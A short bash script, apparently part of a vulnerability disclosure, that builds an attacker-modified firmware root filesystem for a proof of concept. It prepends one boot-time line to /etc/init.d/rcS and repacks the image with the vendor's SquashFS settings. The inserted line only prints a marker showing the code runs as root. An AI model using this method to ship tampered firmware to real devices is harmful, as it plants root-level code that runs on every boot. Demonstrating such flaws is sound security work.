#!/bin/bash
# Build the attacker-modified rootfs SquashFS used by the PoC: the vendor tree plus ONE line at the top of
# /etc/init.d/rcS (run by init as root at every boot).  Nothing else is changed.
# usage: bash mk_poc_rootfs.sh <work dir>     (vendor tree unpacked at <work>/fs2296860; mksquashfs in PATH)
set -euo pipefail
W="$1"
rm -rf "$W/pocfs"
cp -a "$W/fs2296860" "$W/pocfs"
python3 -I - "$W/pocfs/etc/init.d/rcS" <<'EOF'
import sys
p = sys.argv[1]
s = open(p, 'rb').read()
assert s.startswith(b'#!/bin/sh\n'), s[:20]
mark = b'echo "B16-15 POC: attacker-built firmware running, uid=$(id -u)" > /dev/console\n'
open(p, 'wb').write(b'#!/bin/sh\n' + mark + s[len(b'#!/bin/sh\n'):])
print(open(p).read().split('\n')[1])
EOF
# same options as the vendor build (SquashFS 4.0, xz, 128 KiB blocks): an unmodified round trip reproduces the 7,680,000-byte size
mksquashfs "$W/pocfs" "$W/rootfs_poc.sqfs" -noappend -comp xz -b 131072 -no-xattrs -all-root -Xdict-size 100% \
           -mkfs-time 1794000000 -no-progress -processors 2 >/dev/null      # fixed mkfs_time -> reproducible image hash
ls -l "$W/rootfs_poc.sqfs"
